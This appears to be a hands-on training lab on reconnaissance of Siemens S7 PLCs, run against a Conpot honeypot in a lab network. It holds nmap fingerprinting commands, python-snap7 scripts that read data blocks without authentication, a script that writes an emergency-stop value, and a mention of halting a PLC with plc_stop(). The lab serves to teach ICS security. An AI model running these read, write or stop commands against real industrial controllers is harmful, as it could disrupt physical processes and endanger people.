# Lab 3 — Siemens S7 Protocol Reconnaissance

**Difficulty:** ⭐⭐  
**Time:** 25 minutes  
**Tools:** `03_s7_recon.py`, `nmap`, `python-snap7`

---

## Objectives

1. Understand the Siemens S7comm protocol and its security model
2. Fingerprint a Siemens PLC using nmap and python-snap7
3. Read CPU information and data blocks without authentication
4. Understand why S7 devices are frequently targeted in ICS attacks

---

## Background

**Siemens S7comm** is a proprietary protocol used by Siemens S7-300, S7-400, S7-1200, and S7-1500 PLCs. It runs over TCP port 102 using the ISO-TSAP transport layer.

The S7 protocol was reverse-engineered by researchers (notably for the Stuxnet analysis in 2010). Key characteristics:
- **S7-300/400**: No authentication at all on the protocol level
- **S7-1200/1500**: Optional authentication, often not enabled
- **Data Blocks (DBs)**: Structured memory areas that store process values
- **Shodan exposure**: Thousands of Siemens PLCs are reachable on the public internet

Our target is **Conpot**, an ICS honeypot that simulates a Siemens S7-200 device. It is realistic enough to fool basic scanners and Python clients.

---

## Prerequisites

```bash
docker exec -it ot-attacker bash
```

Verify Conpot is running:
```bash
nc -vz 192.168.10.20 102
```

---

## Tasks

### Task 3.1 — nmap Fingerprinting

```bash
# Service version detection
nmap -sV -p 102 192.168.10.20

# Run the s7-info NSE script
nmap -p 102 --script s7-info 192.168.10.20
```

The `s7-info` script speaks enough S7 protocol to get the CPU's identification.

**Questions:**
- What CPU module type is reported?
- What firmware version is shown?
- How does this information help an attacker (hint: known vulnerabilities)?

---

### Task 3.2 — Full S7 Recon with python-snap7

```bash
python3 scripts/03_s7_recon.py
```

**Questions:**
- What fields does the CPU info response contain?
- Compare this to what an OT engineer would see in the Siemens TIA Portal or Step 7 software
- What is the CPU operating state (RUN/STOP)?

---

### Task 3.3 — Manual python-snap7 Exploration

```python
python3 << 'EOF'
import snap7
from snap7.types import Areas

client = snap7.Client()
client.connect('192.168.10.20', 0, 1, 102)
print("Connected")

# Read DB1 (10 bytes starting at offset 0)
data = bytearray(client.read_area(Areas.DB, 1, 0, 10))
print("DB1 raw:", data.hex())

# Decode fields
print(f"Chemical level: {data[0]}%")
print(f"Dosing pump:    {'ON' if data[1] else 'OFF'}")
print(f"pH value:       {data[3]/10:.1f}")
print(f"Emergency stop: {'ACTIVE' if data[5] else 'OFF'}")

client.disconnect()
EOF
```

---

### Task 3.4 — Attempt Write to S7 Device

Try writing the emergency stop to DB1.DBB5:

```python
python3 << 'EOF'
import snap7
from snap7.types import Areas

client = snap7.Client()
client.connect('192.168.10.20', 0, 1, 102)

# Attempt to set emergency stop (DB1, offset 5, 1 byte, value=1)
data = bytes([1])
try:
    client.write_area(Areas.DB, 1, 5, data)
    print("Write succeeded — no write protection!")
    # Read back to verify
    val = bytearray(client.read_area(Areas.DB, 1, 5, 1))
    print(f"DB1.DBB5 = {val[0]}")
except Exception as e:
    print(f"Write failed: {e}")
    print("(Conpot may restrict writes — this is common in older Siemens PLCs too)")

client.disconnect()
EOF
```

**Questions:**
- Did the write succeed?
- On a real unprotected Siemens S7-300, what would happen?
- The command `client.plc_stop()` would halt the PLC entirely — what impact would that have on the process?

---

### Task 3.5 — Compare Protocols

Write a Python script that reads data from BOTH PLCs simultaneously and compares:

```python
python3 << 'EOF'
import snap7
from snap7.types import Areas
from pymodbus.client import ModbusTcpClient

# Read from OpenPLC via Modbus
modbus = ModbusTcpClient('192.168.10.10', port=502)
modbus.connect()
regs = modbus.read_holding_registers(0, 10, slave=1).registers
modbus.close()

# Read from Conpot via S7
s7 = snap7.Client()
s7.connect('192.168.10.20', 0, 1, 102)
db1 = bytearray(s7.read_area(Areas.DB, 1, 0, 8))
s7.disconnect()

print("=== OpenPLC (Modbus TCP) ===")
print(f"Tank level:    {regs[0]/10:.1f}%")
print(f"Pump status:   {'ON' if regs[2] else 'OFF'}")

print("\n=== Conpot (S7comm) ===")
print(f"Chemical lvl:  {db1[0]}%")
print(f"Dosing pump:   {'ON' if db1[1] else 'OFF'}")
print(f"pH value:      {db1[3]/10:.1f}")
EOF
```

---

## Discussion

1. S7-300/400 PLCs have no authentication on port 102. Why did Siemens design it this way?
2. Stuxnet specifically targeted S7-315 and S7-417 PLCs. What protocol did it use to modify PLC programs?
3. The newer S7-1500 has better security. What features does it add?
4. How would you detect an S7 connection from an unauthorized host?

---

See [solutions/lab3_solutions.md](solutions/lab3_solutions.md) for expected outputs.
